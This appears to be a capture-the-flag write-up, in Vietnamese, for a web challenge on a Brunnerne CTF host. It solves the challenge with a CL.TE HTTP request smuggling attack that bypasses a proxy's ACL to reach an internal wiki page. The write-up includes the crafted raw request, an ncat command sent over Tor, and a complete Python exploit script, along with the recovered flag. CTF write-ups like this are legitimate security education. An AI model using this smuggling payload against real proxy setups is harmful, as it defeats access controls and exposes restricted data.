## Welcome Aboard
![image](https://hackmd.io/_uploads/ryMZ56twfl.png)
![image](https://hackmd.io/_uploads/HyUSo6YDzg.png)

### Recon
- Một wiki nội bộ của Brunnerne Inc." — **ASP.NET Core hosted trên Kestrel** (header `Server: Kestrel`)
- form `POST /search` + 6 posts
- `robots.txt` leak path ẩn:
  ```
  User-agent: *
  Disallow: /wiki/internal/flag
  ```
- truy cập trực tiếp `/wiki/internal/flag` → proxy chặn tại edge:
  ```
  HTTP/1.1 403 Forbidden
  Access is forbidden.
  ```

**Hint**: "IT is confident every chunk reaches the backend, exactly as expected"* → keyword **chunk** ⇒ `Transfer-Encoding: chunked` ⇒ đang nói thẳng về **HTTP request smuggling**

### Vuln
   - `GET /wiki/internal/flag` → `403` từ **proxy**, không phải từ app, app trả 200 nếu tới được, vì trang này chỉ không được link từ wiki công khai, không có auth logic
   - ACL của proxy chỉ inspect **request line của request đầu tiên** trên connection

**CL.TE desync**
   - Gửi request mang cả hai `Content-Length` và `Transfer-Encoding: chunked`
   - frontend đọc đúng `Content-Length` byte → coi đó là một request hoàn chỉnh → forward hết, không có phần thừa
   - backend parse theo `chunked` → request đầu kết thúc tại chunk `0` → phần byte còn lại trong buffer được parse thành request tiếp theo trên cùng connection
   - request tiếp theo là `GET /wiki/internal/flag` smuggled, không bao giờ đi qua ACL của proxy
   - response được pipeline trả về trên cùng connection → ta nhận cả 2 response

=> tính `Content-Length` chính xác bằng tổng byte của phần body chunked (`0\r\n\r\n` + toàn bộ smuggled request) → sai 1 byte là desync hỏng/connection reset

### Kill chain

```!
robots.txt (recon)  → lộ /wiki/internal/flag  → GET trực tiếp → 403 (ACL tại proxy/edge) → hint "chunk" + kestrel backend → nghi CL.TE smuggling → POST /search với CL + TE: chunked → frontend: đọc theo CL → forward hết 1 request, giữ connection → backend: parse chunked → request 1 kết thúc ở chunk "0" → phần còn lại = GET /wiki/internal/flag (request 2) → Backend serve trang internal, response pipeline về → FLAG
```

**(proxy/backend desync khi xử lý CL vs TE) + 1 leak (robots.txt) → bypass ACL → đọc trang internal**

### Exploit

#### check

```js
$ curl -s https://<target>:1337/robots.txt
User-agent: *
Disallow: /wiki/internal/flag

$ curl -i https://<target>:1337/wiki/internal/flag
HTTP/1.1 403 Forbidden
Access is forbidden.
```

### craft payload CL.TE

- smuggle `GET /wiki/internal/flag` bên trong body chunked của một `POST /search` vô dụng:

```
POST /search HTTP/1.1
Host: <target>:1337
Content-Type: application/x-www-form-urlencoded
Content-Length: 132
Transfer-Encoding: chunked

0

GET /wiki/internal/flag HTTP/1.1
Host: <target>:1337
Connection: close

```

- **`Transfer-Encoding: chunked`** backend đọc body theo chunk, chunk `0` (là`0\r\n\r\n`) = kết thúc request 1
- **`Content-Length: 132`** frontend đọc đúng số byte này tính từ sau blank line: `0\r\n\r\n` (5 byte) + toàn bộ smuggled GET request, đếm sai là fail
- **`Connection: close`** trong smuggled request, ép backend đóng sau khi trả response thứ 2, tránh treo connection

#### fire qua ncat (qua Tor SOCKS5)

```bash
(cat payload.bin; sleep 10) | ncat --proxy 127.0.0.1:9050 --proxy-type socks5 \
  --ssl welcome-aboard-2e85df6739999bea-global.challs.brunnerne.xyz 1337
```

#### đọc response pipeline

- cùng một connection trả về 2 response liên tiếp

```
--- response 0: HTTP/1.1 200 OK          ← POST /search bình thường
Search Results ... 0 result(s) ...

--- response 1: HTTP/1.1 200 OK          ← response của request smuggled
Q4 Payroll Notes (Internal) ... These notes are for the payroll team only
and are not linked from the public wiki. Flag: brunner{00ps_th4t_p4g3_w4s_1nt3rn4l}
```

```python
#!/usr/bin/env python3
import socks, ssl, socket, time, re, sys

HOST = "welcome-aboard-2e85df6739999bea-global.challs.brunnerne.xyz"
PORT = 1337
PATH = sys.argv[1] if len(sys.argv) > 1 else "/wiki/internal/flag"

# Request smuggled nằm trong body chunked của POST vô hại
body = ("0\r\n\r\n"
        f"GET {PATH} HTTP/1.1\r\nHost: {HOST}:{PORT}\r\nConnection: close\r\n\r\n")
payload = (f"POST /search HTTP/1.1\r\nHost: {HOST}:{PORT}\r\n"
           "Content-Type: application/x-www-form-urlencoded\r\n"
           f"Content-Length: {len(body)}\r\n"          # frontend đọc đúng số byte này
           "Transfer-Encoding: chunked\r\n\r\n"          # backend parse chunked thay vì CL
           + body)

s = socks.socksocket()
s.set_proxy(socks.SOCKS5, "127.0.0.1", 9050)             # Tor
s.settimeout(25)
s.connect((HOST, PORT))
ss = ssl.create_default_context().wrap_socket(s, server_hostname=HOST)
ss.sendall(payload.encode())

data, deadline = b"", time.time() + 8
while time.time() < deadline:
    try:
        chunk = ss.recv(65536)
        if not chunk:
            break
        data += chunk
        deadline = time.time() + 2
    except socket.timeout:
        break
ss.close()

raw = data.decode("latin1", "replace")
for i, part in enumerate(p for p in re.split(r"(?=HTTP/1\.1 \d{3})", raw) if p.strip()):
    head, _, body = part.partition("\r\n\r\n")
    print(f"--- response {i}: {head.splitlines()[0]}")
    text = re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ",
                   re.sub(r"<style.*?</style>", "", body, flags=re.S))).strip()
    print(text[:400])
m = re.search(r"brunner\{[^}]*\}", raw)
print(f"\n[FLAG] {m.group(0)}" if m else "[!] no flag found")
```

### Flag

```
brunner{00ps_th4t_p4g3_w4s_1nt3rn4l}
```